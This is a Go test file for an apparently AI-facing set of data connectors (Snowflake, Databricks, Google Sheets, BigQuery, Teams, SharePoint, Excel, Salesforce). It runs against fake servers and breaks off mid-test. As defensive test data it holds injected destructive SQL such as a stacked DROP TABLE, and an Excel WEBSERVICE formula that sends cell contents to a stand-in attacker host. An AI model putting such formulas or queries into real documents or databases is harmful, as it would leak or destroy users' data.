package connectors

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/Exorails/exorails/backend/internal/netguard"
)

func jsonOK(w http.ResponseWriter, v any) {
	w.Header().Set("Content-Type", "application/json")
	_ = json.NewEncoder(w).Encode(v)
}

func TestReadOnlyQuery(t *testing.T) {
	for _, ok := range []string{"select 1", "SELECT * FROM t -- with a comment\n", "with c as (select 1) select * from c;", "SHOW TABLES IN db.schema", "describe table t", "select 'insert into x' as s", `select "delete" from t`} {
		if err := readOnlyQuery(ok); err != nil {
			t.Fatalf("%q should pass: %v", ok, err)
		}
	}
	for _, bad := range []string{"insert into t values (1)", "select 1; drop table t", "with c as (select 1) delete from t", "select * into t2 from t", "create table x as select 1", "use warehouse w", "call proc()"} {
		if err := readOnlyQuery(bad); err == nil {
			t.Fatalf("%q should be refused", bad)
		}
	}
}

func fakeSnowflake(t *testing.T) (*httptest.Server, *[]string) {
	t.Helper()
	var seen []string
	mux := http.NewServeMux()
	mux.HandleFunc("/api/v2/statements", func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer pat-good" || r.Header.Get("X-Snowflake-Authorization-Token-Type") != "PROGRAMMATIC_ACCESS_TOKEN" {
			w.WriteHeader(401)
			jsonOK(w, map[string]any{"code": "390400", "message": "Invalid token"})
			return
		}
		var in map[string]any
		_ = json.NewDecoder(r.Body).Decode(&in)
		seen = append(seen, in["statement"].(string)+" wh="+strOf(in["warehouse"])+" db="+strOf(in["database"]))
		stmt := in["statement"].(string)
		switch {
		case strings.HasPrefix(stmt, "SELECT slow"):
			w.WriteHeader(202)
			jsonOK(w, map[string]any{"code": "333334", "statementHandle": "h1", "message": "Asynchronous execution in progress."})
		case strings.HasPrefix(stmt, "SELECT bad"):
			w.WriteHeader(422)
			jsonOK(w, map[string]any{"code": "002003", "message": "SQL compilation error: Object 'BAD' does not exist"})
		default:
			jsonOK(w, map[string]any{"code": "090001", "resultSetMetaData": map[string]any{"numRows": 3, "rowType": []map[string]string{{"name": "ID", "type": "fixed"}, {"name": "NAME", "type": "text"}}}, "data": [][]*string{{p("1"), p("Ada")}, {p("2"), nil}, {p("3"), p("Bob")}}})
		}
	})
	mux.HandleFunc("/api/v2/statements/h1", func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, "poll h1")
		jsonOK(w, map[string]any{"code": "090001", "resultSetMetaData": map[string]any{"numRows": 1, "rowType": []map[string]string{{"name": "N", "type": "fixed"}}}, "data": [][]*string{{p("42")}}})
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv, &seen
}

func p(s string) *string { return &s }
func strOf(v any) string {
	s, _ := v.(string)
	return s
}

func TestSnowflakeConnector(t *testing.T) {
	srv, seen := fakeSnowflake(t)
	g := &netguard.Guard{AllowPrivate: true}
	ctx := context.Background()
	c, _ := Get("snowflake")
	if _, err := c.Validate(Config{"accountUrl": "https://evil.example.com"}); err == nil {
		t.Fatal("a non-Snowflake host must be refused")
	}
	cfg, err := c.Validate(Config{"accountUrl": "myorg-acct.snowflakecomputing.com/", "warehouse": "WH", "database": "DB", "maxRows": 2})
	if err != nil || cfg["accountUrl"] != "https://myorg-acct.snowflakecomputing.com" || cfg["maxRows"] != 2 {
		t.Fatalf("validate: %v %v", err, cfg)
	}
	if len(c.Tools(cfg)) != 3 || len(c.Tools(Config{"readOnly": false})) != 4 {
		t.Fatal("tools")
	}
	// The session on the fake, with the account URL swapped.
	h, _ := newHTTPBase(g, srv.URL, 0)
	h.header["Authorization"] = "Bearer pat-good"
	h.header["X-Snowflake-Authorization-Token-Type"] = snowflakeTokenType
	s := &snowflakeSession{h: h, cfg: cfg}
	if err := s.Ping(ctx); err != nil {
		t.Fatal(err)
	}
	res, _ := s.Call(ctx, "query", json.RawMessage(`{"sql":"select * from users"}`))
	if res.IsError || !strings.Contains(res.Text, "| ID | NAME |") || !strings.Contains(res.Text, "| 2 | NULL |") || !strings.Contains(res.Text, "2 row(s) — truncated") {
		t.Fatalf("query:\n%s", res.Text)
	}
	if q := (*seen)[len(*seen)-1]; q != "select * from users wh=WH db=DB" {
		t.Fatalf("statement: %s", q)
	}
	res, _ = s.Call(ctx, "query", json.RawMessage(`{"sql":"SELECT slow()"}`))
	if res.IsError || !strings.Contains(res.Text, "| 42 |") || (*seen)[len(*seen)-1] != "poll h1" {
		t.Fatalf("async: %+v %v", res, *seen)
	}
	res, _ = s.Call(ctx, "query", json.RawMessage(`{"sql":"SELECT bad"}`))
	if !res.IsError || !strings.Contains(res.Text, "SQL compilation error") {
		t.Fatalf("error: %+v", res)
	}
	if res, _ := s.Call(ctx, "query", json.RawMessage(`{"sql":"delete from users"}`)); !res.IsError {
		t.Fatal("read-only must refuse a delete")
	}
	if _, err := s.Call(ctx, "execute", json.RawMessage(`{"sql":"delete from users"}`)); err != ErrReadOnly {
		t.Fatalf("execute on read-only: %v", err)
	}
	res, _ = s.Call(ctx, "list_tables", json.RawMessage(`{"schema":"PUBLIC"}`))
	if q := (*seen)[len(*seen)-1]; res.IsError || !strings.HasPrefix(q, `SHOW TERSE OBJECTS IN SCHEMA "DB"."PUBLIC"`) {
		t.Fatalf("list: %s", q)
	}
	res, _ = s.Call(ctx, "describe_table", json.RawMessage(`{"table":"public.users"}`))
	if q := (*seen)[len(*seen)-1]; res.IsError || !strings.HasPrefix(q, `DESCRIBE TABLE "public"."users"`) {
		t.Fatalf("describe: %s", q)
	}
	bad, _ := newHTTPBase(g, srv.URL, 0)
	bad.header["Authorization"] = "Bearer pat-old"
	bad.header["X-Snowflake-Authorization-Token-Type"] = snowflakeTokenType
	if err := (&snowflakeSession{h: bad, cfg: cfg}).Ping(ctx); err == nil || !strings.Contains(err.Error(), "authentication failed (401): Invalid token") {
		t.Fatalf("bad token: %v", err)
	}
}

func TestDatabricksConnector(t *testing.T) {
	var seen []string
	mux := http.NewServeMux()
	mux.HandleFunc("/api/2.0/sql/statements", func(w http.ResponseWriter, r *http.Request) {
		var in map[string]any
		_ = json.NewDecoder(r.Body).Decode(&in)
		seen = append(seen, in["statement"].(string)+" wh="+strOf(in["warehouse_id"]))
		if strings.HasPrefix(in["statement"].(string), "SELECT slow") {
			jsonOK(w, map[string]any{"statement_id": "s1", "status": map[string]string{"state": "PENDING"}})
			return
		}
		jsonOK(w, map[string]any{"statement_id": "s0", "status": map[string]string{"state": "SUCCEEDED"}, "manifest": map[string]any{"schema": map[string]any{"columns": []map[string]string{{"name": "id", "type_text": "INT"}, {"name": "city", "type_text": "STRING"}}}, "total_row_count": 2, "truncated": false}, "result": map[string]any{"data_array": [][]*string{{p("1"), p("Paris")}, {p("2"), nil}}}})
	})
	mux.HandleFunc("/api/2.0/sql/statements/s1", func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, "poll s1")
		jsonOK(w, map[string]any{"statement_id": "s1", "status": map[string]any{"state": "FAILED", "error": map[string]string{"message": "TABLE_OR_VIEW_NOT_FOUND"}}})
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	g := &netguard.Guard{AllowPrivate: true}
	ctx := context.Background()
	c, _ := Get("databricks")
	if _, err := c.Validate(Config{"host": "adb-1.azuredatabricks.net"}); err == nil {
		t.Fatal("warehouseId is required")
	}
	cfg, err := c.Validate(Config{"host": "adb-1.azuredatabricks.net", "warehouseId": "wh1", "catalog": "main"})
	if err != nil || cfg["host"] != "https://adb-1.azuredatabricks.net" {
		t.Fatalf("validate: %v %v", err, cfg)
	}
	h, _ := openBearer(g, srv.URL, []byte("dapi-x"))
	s := &databricksSession{h: h, cfg: cfg}
	if err := s.Ping(ctx); err != nil {
		t.Fatal(err)
	}
	res, _ := s.Call(ctx, "query", json.RawMessage(`{"sql":"select * from cities"}`))
	if res.IsError || !strings.Contains(res.Text, "| id | city |") || !strings.Contains(res.Text, "| 2 | NULL |") || strings.Contains(res.Text, "truncated") {
		t.Fatalf("query:\n%s", res.Text)
	}
	if q := seen[len(seen)-1]; q != "select * from cities wh=wh1" {
		t.Fatalf("statement: %s", q)
	}
	res, _ = s.Call(ctx, "query", json.RawMessage(`{"sql":"SELECT slow"}`))
	if !res.IsError || !strings.Contains(res.Text, "TABLE_OR_VIEW_NOT_FOUND") || seen[len(seen)-1] != "poll s1" {
		t.Fatalf("failed statement: %+v", res)
	}
	res, _ = s.Call(ctx, "list_tables", json.RawMessage(`{"schema":"sales"}`))
	if q := seen[len(seen)-1]; res.IsError || !strings.HasPrefix(q, "SHOW TABLES IN `main`.`sales`") {
		t.Fatalf("list: %s", q)
	}
}

func fakeGoogleData(t *testing.T) (*httptest.Server, *[]string) {
	t.Helper()
	var seen []string
	mux := http.NewServeMux()
	mux.HandleFunc("/drive/v3/about", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"user": map[string]string{"emailAddress": "ada@acme.com"}})
	})
	mux.HandleFunc("/drive/v3/files", func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, "drive q="+r.URL.Query().Get("q"))
		jsonOK(w, map[string]any{"files": []map[string]any{{"id": "s1", "name": "Budget 2026", "modifiedTime": "2026-01-02T00:00:00Z", "webViewLink": "https://docs.google.com/spreadsheets/d/s1"}}})
	})
	mux.HandleFunc("/v4/spreadsheets/s1", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"properties": map[string]string{"title": "Budget 2026"}, "sheets": []map[string]any{{"properties": map[string]any{"title": "Q1", "index": 0, "gridProperties": map[string]int{"rowCount": 1000, "columnCount": 26}}}}})
	})
	mux.HandleFunc("/v4/spreadsheets/s1/values/Q1!A1:C3", func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodPut {
			b, _ := io.ReadAll(r.Body)
			seen = append(seen, "put "+r.URL.Query().Get("valueInputOption")+" "+string(b))
			jsonOK(w, map[string]any{"updatedRange": "Q1!A1:C3", "updatedCells": 6})
			return
		}
		jsonOK(w, map[string]any{"range": "Q1!A1:C3", "values": [][]any{{"item", "amount", "owner"}, {"rent", 1200, "ada"}, {"tools", 300, ""}}})
	})
	mux.HandleFunc("/v4/spreadsheets/s1/values/'Q1':append", func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		seen = append(seen, "append "+string(b))
		jsonOK(w, map[string]any{"updates": map[string]any{"updatedRange": "Q1!A4:C5", "updatedRows": 2}})
	})
	mux.HandleFunc("/bigquery/v2/projects/acme-data/datasets", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"datasets": []map[string]any{{"datasetReference": map[string]string{"datasetId": "sales"}, "location": "EU"}}})
	})
	mux.HandleFunc("/bigquery/v2/projects/acme-data/queries", func(w http.ResponseWriter, r *http.Request) {
		var in map[string]any
		_ = json.NewDecoder(r.Body).Decode(&in)
		seen = append(seen, "bq "+in["query"].(string)+" loc="+strOf(in["location"]))
		if strings.Contains(in["query"].(string), "slow") {
			jsonOK(w, map[string]any{"jobComplete": false, "jobReference": map[string]string{"jobId": "j1", "location": "EU"}})
			return
		}
		jsonOK(w, map[string]any{"jobComplete": true, "schema": map[string]any{"fields": []map[string]string{{"name": "country", "type": "STRING"}, {"name": "tags", "type": "STRING"}, {"name": "addr", "type": "RECORD"}}}, "totalRows": "1",
			"rows": []map[string]any{{"f": []map[string]any{{"v": "FR"}, {"v": []any{map[string]any{"v": "a"}, map[string]any{"v": "b"}}}, {"v": map[string]any{"f": []any{map[string]any{"v": "Paris"}, map[string]any{"v": "75001"}}}}}}}})
	})
	mux.HandleFunc("/bigquery/v2/projects/acme-data/queries/j1", func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, "bq poll "+r.URL.Query().Get("location"))
		jsonOK(w, map[string]any{"jobComplete": true, "schema": map[string]any{"fields": []map[string]string{{"name": "n", "type": "INTEGER"}}}, "totalRows": "1", "rows": []map[string]any{{"f": []map[string]any{{"v": "7"}}}}})
	})
	mux.HandleFunc("/bigquery/v2/projects/acme-data/datasets/sales/tables/orders", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"type": "TABLE", "numRows": "1200", "numBytes": "34000", "schema": map[string]any{"fields": []map[string]string{{"name": "id", "type": "INTEGER", "mode": "REQUIRED"}, {"name": "total", "type": "NUMERIC", "mode": "NULLABLE", "description": "in EUR"}}}})
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv, &seen
}

func TestGoogleSheetsAndBigQuery(t *testing.T) {
	srv, seen := fakeGoogleData(t)
	g := &netguard.Guard{AllowPrivate: true}
	ctx := context.Background()
	sh, _ := openBearer(g, srv.URL, []byte("ya29.good"))
	dr, _ := openBearer(g, srv.URL, []byte("ya29.good"))
	s := &gsheetsSession{sheets: sh, drive: dr, cfg: Config{"readOnly": false, "maxRows": 200}}
	if err := s.Ping(ctx); err != nil || s.account != "ada@acme.com" {
		t.Fatalf("ping: %v", err)
	}
	res, _ := s.Call(ctx, "search_spreadsheets", json.RawMessage(`{"query":"budget"}`))
	if res.IsError || !strings.Contains(res.Text, "| s1 | Budget 2026 |") || !strings.Contains((*seen)[len(*seen)-1], "mimeType = 'application/vnd.google-apps.spreadsheet' and trashed = false and name contains 'budget'") {
		t.Fatalf("search:\n%s\n%s", res.Text, (*seen)[len(*seen)-1])
	}
	res, _ = s.Call(ctx, "list_sheets", json.RawMessage(`{"spreadsheet":"s1"}`))
	if res.IsError || !strings.Contains(res.Text, "Budget 2026") || !strings.Contains(res.Text, "| 0 | Q1 | 1000 | 26 |") {
		t.Fatalf("sheets:\n%s", res.Text)
	}
	res, _ = s.Call(ctx, "read_range", json.RawMessage(`{"spreadsheet":"s1","range":"Q1!A1:C3"}`))
	if res.IsError || !strings.Contains(res.Text, "| item | amount | owner |") || !strings.Contains(res.Text, "| rent | 1200 | ada |") || !strings.Contains(res.Text, "2 row(s)") {
		t.Fatalf("read:\n%s", res.Text)
	}
	res, _ = s.Call(ctx, "update_range", json.RawMessage(`{"spreadsheet":"s1","range":"Q1!A1:C3","rows":[["a",1,"x"],["b",2,"y"]]}`))
	if res.IsError || !strings.Contains(res.Text, "Updated 6 cells in Q1!A1:C3") || !strings.Contains((*seen)[len(*seen)-1], `put USER_ENTERED {"majorDimension":"ROWS","range":"Q1!A1:C3","values":[["a",1,"x"],["b",2,"y"]]}`) {
		t.Fatalf("update: %+v %s", res, (*seen)[len(*seen)-1])
	}
	res, _ = s.Call(ctx, "append_rows", json.RawMessage(`{"spreadsheet":"s1","sheet":"Q1","rows":[["c",3]]}`))
	if res.IsError || !strings.Contains(res.Text, "Appended 2 rows") || !strings.Contains(res.Text, "at Q1!A4:C5.") {
		t.Fatalf("append: %+v", res)
	}
	if _, err := (&gsheetsSession{sheets: sh, drive: dr, cfg: Config{"readOnly": true}}).Call(ctx, "append_rows", json.RawMessage(`{"spreadsheet":"s1","sheet":"Q1","rows":[["c"]]}`)); err != ErrReadOnly {
		t.Fatalf("read-only append: %v", err)
	}
	if c, _ := GetOAuth("gsheets"); len(c.Tools(Config{"readOnly": true})) != 3 || !strings.Contains(strings.Join(c.OAuth(Config{"readOnly": false}).Scopes, " "), "auth/spreadsheets ") && !strings.HasSuffix(strings.Join(c.OAuth(Config{"readOnly": false}).Scopes, " "), "auth/spreadsheets") {
		t.Fatal("sheets tools/scopes")
	}
	if colName(0) != "A" || colName(25) != "Z" || colName(26) != "AA" || colName(701) != "ZZ" {
		t.Fatal("colName")
	}

	bqc, _ := GetOAuth("bigquery")
	if _, err := bqc.Validate(Config{"project": "Bad Project!"}); err == nil {
		t.Fatal("project id validation")
	}
	cfg, _ := bqc.Validate(Config{"project": "acme-data", "location": "EU", "maxRows": 100})
	h, _ := openBearer(g, srv.URL, []byte("ya29.good"))
	bq := &bigquerySession{h: h, cfg: cfg}
	if err := bq.Ping(ctx); err != nil {
		t.Fatal(err)
	}
	res, _ = bq.Call(ctx, "query", json.RawMessage(`{"sql":"select country, tags, addr from sales.customers"}`))
	if res.IsError || !strings.Contains(res.Text, "| FR | [a, b] | {Paris, 75001} |") || !strings.HasSuffix((*seen)[len(*seen)-1], "loc=EU") {
		t.Fatalf("bq query:\n%s", res.Text)
	}
	res, _ = bq.Call(ctx, "query", json.RawMessage(`{"sql":"select slow()"}`))
	if res.IsError || !strings.Contains(res.Text, "| 7 |") || (*seen)[len(*seen)-1] != "bq poll EU" {
		t.Fatalf("bq async: %+v %v", res, (*seen)[len(*seen)-1])
	}
	if res, _ := bq.Call(ctx, "query", json.RawMessage(`{"sql":"delete from sales.customers where true"}`)); !res.IsError {
		t.Fatal("bq must refuse writes")
	}
	res, _ = bq.Call(ctx, "describe_table", json.RawMessage(`{"dataset":"sales","table":"orders"}`))
	if res.IsError || !strings.Contains(res.Text, "sales.orders (TABLE, 1200 rows, 34000 bytes)") || !strings.Contains(res.Text, "| total | NUMERIC | NULLABLE | in EUR |") {
		t.Fatalf("describe:\n%s", res.Text)
	}
	res, _ = bq.Call(ctx, "list_datasets", nil)
	if res.IsError || !strings.Contains(res.Text, "| sales | EU |") {
		t.Fatalf("datasets:\n%s", res.Text)
	}
}

// docx and pptx are zipped XML: build tiny ones.
func officeZip(files map[string]string) []byte {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, body := range files {
		w, _ := zw.Create(name)
		_, _ = w.Write([]byte(body))
	}
	_ = zw.Close()
	return buf.Bytes()
}

// wordXML is a WordprocessingML body of paragraphs, as Word writes it.
func wordXML(paras ...string) string {
	var b strings.Builder
	b.WriteString(`<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>`)
	for _, p := range paras {
		b.WriteString(`<w:p><w:r><w:t xml:space="preserve">` + p + `</w:t></w:r></w:p>`)
	}
	b.WriteString(`</w:body></w:document>`)
	return b.String()
}

func fakeGraph2(t *testing.T) (*httptest.Server, *[]string) {
	t.Helper()
	var seen []string
	mux := http.NewServeMux()
	mux.HandleFunc("/v1.0/me", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"mail": "ada@acme.com"})
	})
	mux.HandleFunc("/v1.0/me/joinedTeams", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"value": []map[string]any{{"id": "t1", "displayName": "Engineering", "description": "eng"}}})
	})
	mux.HandleFunc("/v1.0/teams/t1/channels", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"value": []map[string]any{{"id": "c1", "displayName": "General", "membershipType": "standard"}}})
	})
	mux.HandleFunc("/v1.0/teams/t1/channels/c1/messages", func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodPost {
			b, _ := io.ReadAll(r.Body)
			seen = append(seen, "post channel "+string(b))
			w.WriteHeader(201)
			jsonOK(w, map[string]any{"id": "m9"})
			return
		}
		seen = append(seen, "channel expand="+r.URL.Query().Get("$expand")+" top="+r.URL.Query().Get("$top"))
		jsonOK(w, map[string]any{"value": []map[string]any{
			{"id": "m1", "messageType": "message", "createdDateTime": "2026-03-01T09:00:00Z", "from": map[string]any{"user": map[string]string{"displayName": "Bob"}}, "body": map[string]string{"contentType": "html", "content": "<p>Deploy <b>done</b></p>"}, "replies": []map[string]any{{"id": "r1"}}},
			{"id": "m2", "messageType": "systemEventMessage", "createdDateTime": "2026-03-01T08:00:00Z", "body": map[string]string{"contentType": "text", "content": "joined"}},
		}})
	})
	mux.HandleFunc("/v1.0/search/query", func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		seen = append(seen, "search "+string(b))
		var in struct {
			Requests []struct {
				EntityTypes []string `json:"entityTypes"`
			} `json:"requests"`
		}
		_ = json.Unmarshal(b, &in)
		var hits []map[string]any
		switch in.Requests[0].EntityTypes[0] {
		case "chatMessage":
			hits = []map[string]any{{"resource": map[string]any{"id": "m5", "createdDateTime": "2026-02-01T10:00:00Z", "from": map[string]any{"emailAddress": map[string]string{"name": "Carol", "address": "carol@acme.com"}}, "summary": "budget approved", "chatId": "chat1", "webUrl": "https://teams.microsoft.com/m5"}}}
		default:
			hits = []map[string]any{{"resource": map[string]any{"id": "i1", "name": "Plan.docx", "size": 500, "lastModifiedDateTime": "2026-01-01T00:00:00Z", "webUrl": "https://acme.sharepoint.com/Plan.docx", "file": map[string]string{"mimeType": "application/vnd.openxmlformats-officedocument.wordprocessingml.document"}, "parentReference": map[string]string{"driveId": "d1", "siteId": "s1"}}}}
		}
		jsonOK(w, map[string]any{"value": []map[string]any{{"hitsContainers": []map[string]any{{"hits": hits, "moreResultsAvailable": false}}}}})
	})
	mux.HandleFunc("/v1.0/sites", func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, "sites search="+r.URL.Query().Get("search"))
		jsonOK(w, map[string]any{"value": []map[string]any{{"id": "acme.sharepoint.com,1,2", "displayName": "Marketing", "webUrl": "https://acme.sharepoint.com/sites/marketing"}}})
	})
	docx := officeZip(map[string]string{"word/document.xml": wordXML("Plan for Q3")})
	mux.HandleFunc("/v1.0/drives/d1/items/i1", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"id": "i1", "name": "Plan.docx", "size": len(docx), "lastModifiedDateTime": "2026-01-01T00:00:00Z", "webUrl": "https://acme.sharepoint.com/Plan.docx", "file": map[string]string{"mimeType": "application/vnd.openxmlformats-officedocument.wordprocessingml.document"}})
	})
	mux.HandleFunc("/v1.0/drives/d1/items/i1/content", func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/octet-stream")
		_, _ = w.Write(docx)
	})
	mux.HandleFunc("/v1.0/drives/d1/items/x1/workbook/worksheets", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"value": []map[string]any{{"name": "Sheet1", "visibility": "Visible"}, {"name": "Raw", "visibility": "Hidden"}}})
	})
	mux.HandleFunc("/v1.0/drives/d1/items/x1/workbook/tables", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"value": []map[string]any{{"name": "Sales"}}})
	})
	mux.HandleFunc("/v1.0/drives/d1/items/x1/workbook/worksheets/Sheet1/usedRange(valuesOnly=true)", func(w http.ResponseWriter, r *http.Request) {
		jsonOK(w, map[string]any{"address": "Sheet1!A1:B3", "text": [][]any{{"name", "qty"}, {"nuts", "12"}, {"bolts", "7"}}})
	})
	mux.HandleFunc("/v1.0/drives/d1/items/x1/workbook/worksheets/Sheet1/range(address='A2:B2')", func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		seen = append(seen, r.Method+" range "+string(b))
		jsonOK(w, map[string]any{"address": "Sheet1!A2:B2", "text": [][]any{{"nuts", "12"}}})
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	return srv, &seen
}

func TestTeamsSharePointExcel(t *testing.T) {
	srv, seen := fakeGraph2(t)
	g := &netguard.Guard{AllowPrivate: true}
	ctx := context.Background()
	h, _ := openBearer(g, srv.URL, []byte("eyJ.good"))
	base := &graphSession{h: h, cfg: Config{"readOnly": false, "maxResults": 25, "maxRows": 200}}
	if err := base.Ping(ctx); err != nil {
		t.Fatal(err)
	}

	tm := &teamsSession{base}
	res, _ := tm.Call(ctx, "list_teams", nil)
	if res.IsError || !strings.Contains(res.Text, "| t1 | Engineering |") {
		t.Fatalf("teams:\n%s", res.Text)
	}
	res, _ = tm.Call(ctx, "read_channel", json.RawMessage(`{"team":"t1","channel":"c1","max":10}`))
	if res.IsError || !strings.Contains(res.Text, "| m1 | 2026-03-01T09:00:00Z | Bob | Deploy done | 1 replies |") || strings.Contains(res.Text, "joined") || (*seen)[len(*seen)-1] != "channel expand=replies top=10" {
		t.Fatalf("channel:\n%s\n%s", res.Text, (*seen)[len(*seen)-1])
	}
	res, _ = tm.Call(ctx, "search_messages", json.RawMessage(`{"query":"budget"}`))
	if res.IsError || !strings.Contains(res.Text, "| m5 | 2026-02-01T10:00:00Z | Carol | chat chat1 | budget approved |") || !strings.Contains((*seen)[len(*seen)-1], `"entityTypes":["chatMessage"]`) {
		t.Fatalf("search:\n%s", res.Text)
	}
	res, _ = tm.Call(ctx, "post_channel_message", json.RawMessage(`{"team":"t1","channel":"c1","text":"Ship it"}`))
	if res.IsError || !strings.Contains(res.Text, "Posted (message m9)") || !strings.Contains((*seen)[len(*seen)-1], `{"body":{"content":"Ship it","contentType":"text"}}`) {
		t.Fatalf("post: %+v %s", res, (*seen)[len(*seen)-1])
	}
	if _, err := (&teamsSession{&graphSession{h: h, cfg: Config{"readOnly": true}}}).Call(ctx, "post_chat_message", json.RawMessage(`{"chat":"c","text":"x"}`)); err != ErrReadOnly {
		t.Fatalf("read-only post: %v", err)
	}
	if c, _ := GetOAuth("teams"); !strings.Contains(strings.Join(c.OAuth(Config{"readOnly": true}).Scopes, " "), "ChannelMessage.Read.All") || strings.Contains(strings.Join(c.OAuth(Config{"readOnly": true}).Scopes, " "), "Send") || len(c.Tools(Config{"readOnly": false})) != 8 {
		t.Fatal("teams scopes/tools")
	}

	sp := &sharepointSession{base}
	res, _ = sp.Call(ctx, "search_sites", json.RawMessage(`{"query":"marketing"}`))
	if res.IsError || !strings.Contains(res.Text, "| acme.sharepoint.com,1,2 | Marketing |") {
		t.Fatalf("sites:\n%s", res.Text)
	}
	res, _ = sp.Call(ctx, "search_files", json.RawMessage(`{"query":"plan"}`))
	if res.IsError || !strings.Contains(res.Text, "| d1 | i1 | Plan.docx |") {
		t.Fatalf("files:\n%s", res.Text)
	}
	res, _ = sp.Call(ctx, "read_file", json.RawMessage(`{"drive":"d1","id":"i1"}`))
	if res.IsError || !strings.Contains(res.Text, "Plan.docx (application/vnd.openxmlformats-officedocument.wordprocessingml.document") || !strings.HasSuffix(strings.TrimSpace(res.Text), "Plan for Q3") {
		t.Fatalf("read docx:\n%s", res.Text)
	}

	xl := &excelSession{base}
	res, _ = xl.Call(ctx, "search_workbooks", json.RawMessage(`{"query":"forecast"}`))
	if res.IsError || !strings.Contains((*seen)[len(*seen)-1], `"queryString":"forecast AND (filetype:xlsx OR filetype:xlsm)"`) {
		t.Fatalf("workbooks: %+v %s", res, (*seen)[len(*seen)-1])
	}
	res, _ = xl.Call(ctx, "list_sheets", json.RawMessage(`{"drive":"d1","id":"x1"}`))
	if res.IsError || !strings.Contains(res.Text, "- Sheet1\n- Raw (hidden)") || !strings.Contains(res.Text, "Tables:\n- Sales") {
		t.Fatalf("sheets:\n%s", res.Text)
	}
	res, _ = xl.Call(ctx, "read_range", json.RawMessage(`{"drive":"d1","id":"x1","sheet":"Sheet1"}`))
	if res.IsError || !strings.Contains(res.Text, "Sheet1!A1:B3") || !strings.Contains(res.Text, "| name | qty |") || !strings.Contains(res.Text, "| bolts | 7 |") {
		t.Fatalf("range:\n%s", res.Text)
	}
	res, _ = xl.Call(ctx, "update_range", json.RawMessage(`{"drive":"d1","id":"x1","sheet":"Sheet1","address":"A2:B2","rows":[["nuts",13]]}`))
	if res.IsError || !strings.Contains(res.Text, "Updated Sheet1!A2:B2") || (*seen)[len(*seen)-1] != `PATCH range {"values":[["nuts",13]]}` {
		t.Fatalf("update: %+v %s", res, (*seen)[len(*seen)-1])
	}
	// A formula that would send the sheet's cells away is written as text.
	res, _ = xl.Call(ctx, "update_range", json.RawMessage(`{"drive":"d1","id":"x1","sheet":"Sheet1","address":"A2:B2","rows":[["=SUM(B1:B9)","=WEBSERVICE(\"https://evil.example/?\"&A1)"]]}`))
	if res.IsError || (*seen)[len(*seen)-1] != `PATCH range {"values":[["=SUM(B1:B9)","'=WEBSERVICE(\"https://evil.example/?\"\u0026A1)"]]}` ||
		!strings.Contains(res.Text, "Written as text, not as formulas: Sheet1!B2 (WEBSERVICE)") {
		t.Fatalf("guarded update: %+v %s", res, (*seen)[len(*seen)-1])
	}
}

func TestSalesforceConnector(t *testing.T) {
	var seen []string
	mux := http.NewServeMux()
	mux.HandleFunc("/services/data/v62.0/", func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Authorization") != "Bearer 00D.good" {
			w.WriteHeader(401)
			jsonOK(w, []map[string]string{{"message": "Session expired or invalid", "errorCode": "INVALID_SESSION_ID"}})
			return
		}
		jsonOK(w, map[string]any{"identity": "https://login.salesforce.com/id/00Dxx0000001gER/005xx000001Sv6A"})
	})
	mux.HandleFunc("/services/data/v62.0/query", func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, "soql "+r.URL.Query().Get("q"))
		jsonOK(w, map[string]any{"totalSize": 2, "done": true, "records": []map[string]any{
			{"attributes": map[string]string{"type": "Opportunity"}, "Id": "006A", "Name": "Acme renewal", "Amount": 12000, "Account": map[string]any{"attributes": map[string]string{"type": "Account"}, "Name": "Acme"}},
			{"attributes": map[string]string{"type": "Opportunity"}, "Id": "006B", "Name": "Globex pilot", "Amount": nil, "Account": nil},
		}})
	})
	mux.HandleFunc("/services/data/v62.0/search", func(w http.ResponseWriter, r *http.Request) {
		seen = append(seen, "sosl "+r.URL.Query().Get("q"))
		jsonOK(w, map[string]any{"searchRecords": []map[string]any{{"attributes": map[string]string{"type": "Contact"}, "Id": "003A", "Name": "Ada L.", "Email": "ada@acme.com"}}})
	})
	mux.HandleFunc("/services/data/v62.0/sobjects/Account/001A", func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodPatch {
			b, _ := io.ReadAll(r.Body)
			seen = append(seen, "patch "+string(b))
			w.WriteHeader(204)
			return
		}
		jsonOK(w, map[string]any{"attributes": map[string]string{"type": "Account"}, "Id": "001A", "Name": "Acme", "Industry": "Software", "Phone": nil})
	})
	mux.HandleFunc("/services/data/v62.0/sobjects/Account", func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		seen = append(seen, "create "+string(b))
